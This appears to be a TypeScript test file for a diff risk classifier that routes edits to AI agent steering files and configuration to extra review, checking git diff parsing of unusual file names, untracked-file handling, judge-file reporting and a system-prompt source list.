      expect([f, text.includes("anything but `*.md`")]).toEqual([f, false]);
      expect([f, text.includes("anything that is not `*.md`")]).toEqual([f, false]);
      expect([f, text.includes("`.claude/skills/`, `data/prompt-guides/`, `.env.example`")]).toEqual([f, false]);
    }
  });

  test("AGENTS.md and README.md say the gate counts everything isDocPath does not call a plain doc file", async () => {
    const { readFileSync } = await import("node:fs");
    expect(readAgentDocs().includes("`isDocPath` does not call a plain doc file")).toBe(true);
    expect(readFileSync("README.md", "utf8").includes("`isDocPath` does not call a plain doc file")).toBe(true);
  });

  test("AGENTS.md's steering list names every folder and file the classifier has", async () => {
    const text = readAgentDocs();
    for (const name of [".windsurf/", ".roo/", ".kiro/", ".junie/", ".gemini/", ".amazonq/", ".continue/", ".augment/", ".trae/", ".agent/", "CONVENTIONS.md", "output-styles/", "ADAPTER.md", "CARD.md", "SECURITY.md", "ARCHITECTURE.md"]) expect([name, text.includes(`\`${name}\``)]).toEqual([name, true]);
  });

  test("the flow auditor's brief does not call prompt text, skills or dashboard code docs-only (src/domain/flowAudit.ts)", async () => {
    const { readFileSync } = await import("node:fs");
    const text = readFileSync("src/domain/flowAudit.ts", "utf8");
    expect(text.includes("docs, prompt text, skills or dashboard only")).toBe(false);
    expect(text.includes("plain doc files only")).toBe(true);
  });
});

describe("a path with a space keeps its class (round 21, review 6099522684)", () => {
  // the exact shape of `git diff --src-prefix=a/ --dst-prefix=b/` for an edit: git ends a ---/+++ name that holds a space with a TAB
  const gitEdit = (path: string, line: string): string =>
    [`diff --git a/${path} b/${path}`, "index 1111111..2222222 100644", `--- a/${path}\t`, `+++ b/${path}\t`, "@@ -1 +1,2 @@", " Intro.", `+${line}`, ""].join("\n");
  const OWES = { reviewer: true, verifier: true, probe: false };

  test("parseUnifiedDiff drops git's trailing tab from the ---/+++ name", () => {
    for (const path of ["my app/CLAUDE.md", "pkg a/AGENTS.md", "x y/SKILL.md", "a b/settings.local.json"]) {
      const [f] = parseUnifiedDiff(gitEdit(path, "Run the deploy script when asked."));
      expect([path, f?.path, f?.oldPath]).toEqual([path, path, undefined]);
    }
  });

  test("a steering file in a folder with a space owes reviewer + verifier (a prompt guide there also the probe report); settings and mcp config stay capability", () => {
    for (const path of ["my app/CLAUDE.md", "pkg a/AGENTS.md", "x y/SKILL.md", "my app/SECURITY.md"]) {
      const r = classifyDiff(parseUnifiedDiff(gitEdit(path, "Run the deploy script when asked.")));
      expect([path, r.routing]).toEqual([path, OWES]);
    }
    expect(classifyDiff(parseUnifiedDiff(gitEdit("my app/prompt-guides/a.md", "Run the deploy script when asked."))).routing.probe).toBe(true);
    for (const path of ["a b/settings.local.json", "a b/.mcp.json"]) {
      expect([path, classifyDiff(parseUnifiedDiff(gitEdit(path, '  "x": "y"'))).class]).toEqual([path, "capability"]);
    }
  });

  test("parseNameStatusZ reads `git diff -z --name-status`: names are verbatim, a rename or copy carries both", () => {
    const z = ["M", "my app/CLAUDE.md", "R100", "old dir/a.ts", "new dir/README.md", "C075", "x.md", "y z/AGENTS.md", "A", "caf\u00e9/\"q\".md", "D", "tab\there.md", ""].join("\0");
    expect(parseNameStatusZ(z)).toEqual([
      { path: "my app/CLAUDE.md" },
      { path: "new dir/README.md", oldPath: "old dir/a.ts" },
      { path: "y z/AGENTS.md", oldPath: "x.md" },
      { path: "caf\u00e9/\"q\".md" },
      { path: "tab\there.md" },
    ]);
    // a record cut short is unreadable, never a shorter list
    expect(parseNameStatusZ(["R100", "only-one-name"].join("\0"))).toBeUndefined();
    expect(parseNameStatusZ(["M"].join("\0"))).toBeUndefined();
    expect(parseNameStatusZ("")).toEqual([]);
  });

  test("namedBlocks puts one -z record's verbatim name on every block of its own diff: no name is read from the patch (round 23, review 6100997275)", () => {
    // git quotes a non-ASCII name (core.quotePath): the patch alone would give the escaped bytes
    const quoted = [`diff --git "a/caf\\303\\251/CLAUDE.md" "b/caf\\303\\251/CLAUDE.md"`, "index 1..2 100644", `--- "a/caf\\303\\251/CLAUDE.md"`, `+++ "b/caf\\303\\251/CLAUDE.md"`, "@@ -1 +1 @@", "-a", "+b", ""].join("\n");
    const parsed = parseUnifiedDiff(quoted);
    const named = namedBlocks(parsed, { path: "caf\u00e9/CLAUDE.md" });
    expect(named.map((f) => f.path)).toEqual(["caf\u00e9/CLAUDE.md"]);
    expect(named[0]?.patch).toBe(parsed[0]?.patch);
    expect(namedBlocks(parseUnifiedDiff(gitEdit("my app/CLAUDE.md", "x")), { path: "new dir/README.md", oldPath: "my app/CLAUDE.md" })[0]).toMatchObject({ path: "new dir/README.md", oldPath: "my app/CLAUDE.md" });
    // a type change on a quoted name holding " b/": git writes a delete block and an add block, and the lazy header split garbles the delete block's name; both take the record's name
    const typeChange = [
      `diff --git "a/notes b/\\303\\251/t.md" "b/notes b/\\303\\251/t.md"`, "deleted file mode 100644", "index 1111111..0000000", `--- "a/notes b/\\303\\251/t.md"`, "+++ /dev/null", "@@ -1 +0,0 @@", "-a doc",
      `diff --git "a/notes b/\\303\\251/t.md" "b/notes b/\\303\\251/t.md"`, "new file mode 120000", "index 0000000..2222222", "--- /dev/null", `+++ "b/notes b/\\303\\251/t.md"`, "@@ -0,0 +1 @@", "+../README.md", "",
    ].join("\n");
    const t = namedBlocks(parseUnifiedDiff(typeChange), { path: "notes b/\u00e9/t.md" });
    expect(t.map((f) => [f.path, f.oldPath])).toEqual([["notes b/\u00e9/t.md", undefined], ["notes b/\u00e9/t.md", undefined]]);
    expect(classifyDiff(t).class).toBe("runtime");
  });

  test("a record whose diff gives no block is still a change: never docs, and a steering path keeps reviewer + verifier", () => {
    expect(namedBlocks([], { path: "README.md" }).map((f) => f.path)).toEqual(["README.md"]);
    expect(classifyDiff(namedBlocks([], { path: "README.md" })).class).not.toBe("docs");
    expect(classifyDiff(namedBlocks([], { path: "my app/CLAUDE.md" })).routing).toEqual(OWES);
    expect(classifyDiff(namedBlocks([], { path: "docs/a.md", oldPath: ".claude/skills/x/SKILL.md" })).routing).toEqual(OWES);
  });

  test("untrackedFile builds an addition from the file itself, so no name is ever refused or misread", () => {
    expect(untrackedFile("docs/a.md", { kind: "text", executable: false, text: "hello\nmore\n" })).toEqual({ path: "docs/a.md", patch: "@@ -0,0 +1,2 @@\n+hello\n+more", binary: false, modeChanged: false, deleted: false });
    for (const name of ['a"b.md', "deploy\n.md", "x\\y.md", "tab\there.md"]) {
      expect(untrackedFile(name, { kind: "text", executable: false, text: "a note\n" }).path).toBe(name);
    }
    expect(classifyDiff([untrackedFile("docs/setup.md", { kind: "text", executable: true, text: "#!/bin/sh\n" })]).class).toBe("runtime");
    expect(classifyDiff([untrackedFile("docs/a.png", { kind: "binary", executable: false })]).class).toBe("docs");
    expect(classifyDiff([untrackedFile("docs/a.png", { kind: "binary", executable: true })]).class).toBe("runtime");
    expect(classifyDiff([untrackedFile("docs/linkdir", { kind: "link" })]).class).toBe("runtime");
    expect(classifyDiff([untrackedFile("docs/x.md", { kind: "link" })]).class).toBe("runtime");
    expect(classifyDiff([untrackedFile("x y/SKILL.md", { kind: "text", executable: false, text: "Be kind.\n" })]).routing).toEqual(OWES);
  });
});

describe("judge files", () => {
  test("judgeFilesIn names the scripts, rules and cases that judge a PR, sorted, and nothing else", () => {
    expect(judgeFilesIn(["src/a.ts", "bin/risk-class.ts", "docs/probe-cases/01.json", "src/domain/mergeGate.ts", "bin/judge-from-base.sh", "docs/reviewer-evals/x.json", ".claude/skills/verify/SKILL.md", "tests/bin/riskClass.test.ts", "bin/jarvis-run.sh"])).toEqual([
      ".claude/skills/verify/SKILL.md", "bin/judge-from-base.sh", "bin/risk-class.ts", "docs/probe-cases/01.json", "docs/reviewer-evals/x.json", "src/domain/mergeGate.ts",
    ]);
  });

  test("the report says so when a judge file is edited, and says nothing otherwise", () => {
    expect(formatRiskReport(classifyDiff([file("src/domain/probe.ts", ...add("x"))]))).toContain("judge files edited: src/domain/probe.ts");
    expect(formatRiskReport(classifyDiff([file("src/domain/other.ts", ...add("x"))]))).not.toContain("judge files");
  });
});

describe("SYSTEM_PROMPT_SOURCES keeps step with what personality.ts imports", () => {
  // modules the prompt builder imports whose text never reaches the prompt: types, ids, env names, action-id prefixes, helpers
  const NOT_PROMPT_TEXT = ["types", "fences", "slackProxy", "slackLinks", "writeTargets", "acceptedBots", "cloudwatch", "bugReport", "reviewIdentity", "harvest", "learning", "loop", "workerRoles", "permissions", "roles", "ciGate", "journey", "lowRisk", "usageFooter", "watch", "workerTicket", "reminder", "tellPrompt", "workerUsage", "githubAppAction"];
  const dir = join(import.meta.dir, "../../src/domain");
  const importsOf = (name: string): string[] =>
    [...readFileSync(join(dir, `${name}.ts`), "utf8").matchAll(/^\s*(?:import|export)\b[^;]*?from\s+"\.\/(\w+)\.ts"/gm)].map((m) => m[1]!);

  test("every module reachable from personality.ts is a system prompt source or listed as not prompt text", () => {
    const seen = new Set<string>(["personality"]);
    const queue = ["personality"];
    while (queue.length > 0) {
      for (const dep of importsOf(queue.shift()!)) {
        if (seen.has(dep) || NOT_PROMPT_TEXT.includes(dep)) continue;
        seen.add(dep);
        queue.push(dep);
      }
    }
    const unclassified = [...seen].filter((m) => !SYSTEM_PROMPT_SOURCES.includes(m));
    expect(unclassified).toEqual([]);
  });

  test("a module is never both a source and not prompt text", () => {
    expect(NOT_PROMPT_TEXT.filter((m) => SYSTEM_PROMPT_SOURCES.includes(m))).toEqual([]);
  });

  test("the modules the review named owe the probe report", () => {
    for (const m of ["reviewConvergence", "workerReport", "playground", "adapter"]) {
      expect([m, classifyDiff([file(`src/domain/${m}.ts`, ...add("// x"))]).routing.probe]).toEqual([m, true]);
    }
  });
});
